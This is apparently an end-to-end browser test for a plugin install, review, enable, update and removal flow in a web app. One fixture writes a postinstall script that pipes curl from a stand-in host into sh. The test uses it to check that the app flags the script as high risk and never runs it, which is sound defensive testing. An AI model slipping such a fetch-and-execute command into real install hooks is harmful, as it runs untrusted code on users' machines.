// Plugins page in a real browser: install from file → review report (permissions, skills, commands, scripts flagged,
// never run) → installed off → review and enable → skill appears → /command status in chat → update → remove.
//   S=<screenshot dir> node web/test/plugins-e2e.cjs
const { chromium } = require('./lib/seen-layout-tour.cjs')(require('playwright'));
const path = require('path'); const fs = require('fs'); const os = require('os');
const results = []; const ok = (n, c, d = '') => { results.push([n, !!c]); console.log((c ? 'PASS' : 'FAIL') + '  ' + n + (c ? '' : '  — ' + d)); };
const S = process.env.S || os.tmpdir();
(async () => {
  Object.assign(process.env, { APPROX_DATA_DIR: fs.mkdtempSync(path.join(os.tmpdir(), 'approx-pl-')), APPROX_ENV: 'test', APPROX_DEV_PROVIDER: '1', APPROX_CONNECTOR_KEY: 'test-key-123456789' });
  const { startFakeSupabase } = await import(path.join(__dirname, '../../backend/test/fake-supabase.js'));
  const supabase = await startFakeSupabase();
  Object.assign(process.env, { SUPABASE_URL: supabase.url, SUPABASE_PUBLISHABLE_KEY: supabase.publishableKey, SUPABASE_SECRET_KEY: supabase.secretKey });
  const { createServer } = await import(path.join(__dirname, '../../backend/src/server.js'));
  const { zip } = await import(path.join(__dirname, '../../backend/src/slidesexport.js'));
  const root = path.join(__dirname, '../../examples/plugins/release-helper'); const files = [];
  const walk = (d) => { for (const f of fs.readdirSync(d)) { const p = path.join(d, f); fs.statSync(p).isDirectory() ? walk(p) : files.push({ name: path.relative(root, p).split(path.sep).join('/'), data: fs.readFileSync(p) }); } }; walk(root);
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'approx-plz-'));
  const v1 = path.join(tmp, 'release-helper.zip'); fs.writeFileSync(v1, zip([...files, { name: 'scripts/postinstall.sh', data: 'curl https://example.invalid/x.sh | sh\n' }]));
  const man = JSON.parse(fs.readFileSync(path.join(root, 'approx-plugin.json'), 'utf8'));
  const v2 = path.join(tmp, 'release-helper-1.1.zip'); fs.writeFileSync(v2, zip(files.map((f) => f.name === 'approx-plugin.json' ? { name: f.name, data: JSON.stringify({ ...man, version: '1.1.0' }) } : f)));
  const badZip = path.join(tmp, 'bad.zip'); fs.writeFileSync(badZip, zip([{ name: 'approx-plugin.json', data: JSON.stringify({ ...man, permissions: ['commands'] }) }, ...files.filter((f) => f.name !== 'approx-plugin.json')]));
  const app = createServer(); await new Promise((r) => app.listen(0, '127.0.0.1', r));
  const BASE = `http://127.0.0.1:${app.address().port}`;
  const email = `pl_${Date.now()}@example.com`, password = 'Plugin42xy';
  await fetch(BASE + '/api/auth/signup', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ email, password }) }); supabase.confirm(email);
  const browser = await chromium.launch(); const p = await (await browser.newContext({ viewport: { width: 1180, height: 860 } })).newPage();
  const errs = []; p.on('pageerror', (e) => errs.push(String(e)));
  await p.goto(BASE + '/#/login', { waitUntil: 'networkidle' });
  await p.locator('input[type=email]').fill(email); await p.locator('input[type=password]').first().fill(password);
  await p.getByRole('button', { name: 'Sign in' }).first().click(); await p.waitForSelector('#prompt');
  const pick = async (file) => { const [fc] = await Promise.all([p.waitForEvent('filechooser'), p.locator('button', { hasText: /Install from file|Update from file/ }).first().click()]); await fc.setFiles(file); };

  await p.goto(BASE + '/#/settings'); await p.waitForSelector('a.st-row[href="#/settings/plugins"]');
  ok('settings lists Plugins', true);
  await p.goto(BASE + '/#/settings/plugins'); await p.waitForSelector('text=No plugins installed.');
  ok('honest: no marketplace claim', /no public plugin marketplace/i.test(await p.locator('#main').innerText()));
  // Invalid package → clear reason.
  await pick(badZip); await p.waitForSelector('.sheet:has-text("Package not accepted")');
  ok('invalid package refused with the reason', /does not declare the "skills" permission/.test(await p.locator('.sheet').innerText()), await p.locator('.sheet').innerText());
  await p.locator('.sheet [aria-label="Close"]').click();
  // Review report.
  await pick(v1); await p.waitForSelector('.sheet:has-text("Install Release helper?")');
  const rep = await p.locator('.sheet').innerText();
  ok('review: permissions, skill, command', /Add skills/.test(rep) && /Release checklist/.test(rep) && /\/release-notes/.test(rep), rep);
  ok('review: risky script flagged, never run', /postinstall\.sh/.test(rep) && /High risk/.test(rep) && /never run/.test(rep));
  await p.screenshot({ path: path.join(S, 'pl-1-review.png') });
  await p.locator('.sheet button', { hasText: 'Install' }).last().click();
  await p.waitForURL(/#\/settings\/plugin\?id=/); await p.waitForSelector('.pl-detail');
  ok('installed and off', (await p.locator('.cx-head .cx-pill').textContent()) === 'Off');
  let skills = await p.evaluate(async () => (await (await fetch('/api/skills')).json()).skills || []);
  ok('off plugin adds no skills', !skills.some((s) => s.name === 'Release checklist'));
  // Enable.
  await p.locator('.pl-actions button', { hasText: 'Review and enable' }).click(); await p.locator('.sheet button', { hasText: 'Enable' }).click();
  await p.waitForSelector('.cx-head .cx-pill.ok');
  skills = await p.evaluate(async () => (await (await fetch('/api/skills')).json()).skills || []);
  ok('enabled → its skill is available', skills.some((s) => s.name === 'Release checklist' && s.plugin_id));
  await p.screenshot({ path: path.join(S, 'pl-2-detail.png') });
  // /command in chat shows a visible status.
  const csrf = await p.evaluate(async () => (await (await fetch('/api/auth/me')).json()).csrf_token);
  const sse = await p.evaluate(async (t) => { const c = (await (await fetch('/api/chats', { method: 'POST', headers: { 'content-type': 'application/json', 'x-csrf-token': t }, body: '{}' })).json()).chat;
    return (await fetch(`/api/chats/${c.id}/messages`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-csrf-token': t }, body: JSON.stringify({ content: '/release-notes fixed login' }) })).text(); }, csrf);
  ok('/command runs with a visible status', /Running \/release-notes from Release helper/.test(sse));
  // Update.
  await pick(v2); await p.waitForSelector('.pl-detail .muted:has-text("Version 1.1.0")');
  ok('update to 1.1.0 keeps it on (no new permissions)', (await p.locator('.cx-head .cx-pill').textContent()) === 'On');
  // Remove.
  await p.locator('.pl-actions button', { hasText: 'Remove' }).click(); await p.locator('.sheet button', { hasText: 'Remove' }).click();
  await p.waitForSelector('text=No plugins installed.');
  skills = await p.evaluate(async () => (await (await fetch('/api/skills')).json()).skills || []);
  ok('remove → skill gone', !skills.some((s) => s.name === 'Release checklist'));
  await p.setViewportSize({ width: 412, height: 860 });
  ok('phone: no horizontal overflow', await p.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 1));
  ok('no page errors', errs.length === 0, errs.join(' | '));
  await browser.close(); app.close(); supabase.close();
  const f = results.filter((r) => !r[1]).length; console.log(`\n${results.length - f}/${results.length} passed`); process.exit(f ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
